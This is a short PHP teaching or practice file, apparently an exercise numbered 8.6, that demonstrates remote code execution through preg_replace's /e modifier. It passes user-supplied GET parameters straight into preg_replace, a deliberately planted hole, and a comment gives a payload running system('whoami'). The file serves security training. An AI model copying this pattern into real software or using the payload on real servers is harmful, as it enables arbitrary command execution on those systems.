<?php
// 8.6 preg_replace 函数绕过：/e 修饰符会将替换字符串作为PHP代码执行
// Payload: ?a=/[0-9]/e&b=system('whoami')&c=1
if (isset($_GET['a'])) {
    echo "这是一个Demo";
    echo preg_replace($_GET['a'],$_GET['b'],$_GET['c']);
} else {
    die("做不出来也没关系啦");
}

?>
